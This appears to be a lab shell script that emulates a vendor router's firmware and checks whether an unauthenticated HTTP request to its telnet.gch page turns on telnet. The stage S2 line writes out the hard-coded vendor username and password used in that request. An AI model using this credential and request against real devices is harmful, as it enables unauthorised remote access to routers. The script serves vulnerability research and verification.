#!/bin/sh
# In-guest observer, stage "ab" (B13-23, telnet.gch).  Same lab prerequisites as observe_poc.sh.  The vendor
# /bin/httpd AND the vendor /bin/telnetd are both started BEFORE any request; the host then sends
#   stage ab1: unauthenticated requests with a WRONG password, then
#   stage ab2: the same request with the hard-coded vendor password.
# All HTTP requests come from the host through hostfwd; none carries a cookie/session.
export PATH=/sbin:/bin:/usr/sbin:/usr/bin
echo "=== B13 netfilter stand-in: iptables/ip6tables exit 0 (generic kernel has no filter/nat tables) ==="
for b in iptables ip6tables; do printf '#!/bin/sh\nexit 0\n' > /bin/$b.stub; chmod 755 /bin/$b.stub; mv -f /bin/$b.stub /bin/$b; done
n=0
while [ $n -lt 40 ]; do
	if [ -f /lab/board-ready ] && pidof pc >/dev/null; then break; fi
	sleep 2
	n=$((n+1))
done
echo "=== B13 pc wait loops=$n uptime=$(cat /proc/uptime) ==="
pidof pc
chroot /lab/view /bin/cat /proc/capability/ponmode
sleep 5
CFG=/var/tmp/cdt_custom.config
{
for k in 00010006 00010007 00010008 00010009 00010010 00010011 00010012 00010013 00010014 00010018 \
         00030003 00030005 00030006 00030007 00030009 00030010 00030011 00030012 00030014 00030015 \
         00030016 00030017 00030020 00030030 00030031 00030032 00030041 00030042 \
         00040001 00040002 00040003 00040004 00040005 00040006 00040007 00040008 00040009 00040010 \
         00040011 00040012 00050000 00050001 00050002 00050003 00050004 00050005 00050007 00050008 \
         00050009 00060001 00060011 00060101 00060201 00060301 00060401 00060402 00060403 00060404 \
         00060405 00060406 00060407 00060408 00060409 00070001 00070101; do echo "0x$k=0x00000000,"; done
echo "0x00030008=0x05600000,"
} > $CFG
echo "=== B13 cdt_custom.config stand-in planted: $(wc -l < $CFG) keys ==="
echo 1 > /proc/sys/net/ipv4/ip_nonlocal_bind
echo 1 > /proc/sys/net/ipv6/bindv6only
/bin/ip addr add 192.168.101.1/24 dev eth0 2>&1
echo "=== B13 vendor files inside the guest (unmodified) ==="
sha256sum /bin/httpd /bin/telnetd /home/httpd/telnet.gch /home/httpd/public/index.gch
cd /lab/view/home/httpd
echo "=== B13 start vendor /bin/httpd and /bin/telnetd (before any request) ==="
chroot /lab/view /bin/telnetd > /lab/telnetd.out 2>&1 &
TPID=$!
chroot /lab/view /bin/httpd > /dev/null 2>&1 &
HPID=$!
sleep 14
state() {
	netstat -lntp 2>/dev/null | grep -v '^Active'
	echo "httpd pid(s): [$(pidof httpd)]  telnetd pid(s): [$(pidof telnetd)]"
	if nc -w 2 127.0.0.1 23 </dev/null > /lab/banner.txt 2>/dev/null; then
		echo "TCP 127.0.0.1:23 banner: [$(cat /lab/banner.txt)]"
	else
		echo "TCP 127.0.0.1:23: connection refused / no listener"
	fi
}
echo "=== STATE S0: no request sent yet ==="
state
echo "=== PROBE ab1 ==="
sleep 22
echo "=== STATE S1: after WRONG password (usr=CMCCAdmin&psw=WrongPass123&cmd=1&telnet.gch) ==="
state
echo "=== PROBE ab2 ==="
sleep 22
echo "=== STATE S2: after hard-coded password (usr=CMCCAdmin&psw=aDm8H%25MdA&cmd=1&telnet.gch) ==="
state
echo "=== B13 vendor telnetd output so far ==="
tail -20 /lab/telnetd.out
echo "=== B13 DONE ==="
sleep 15
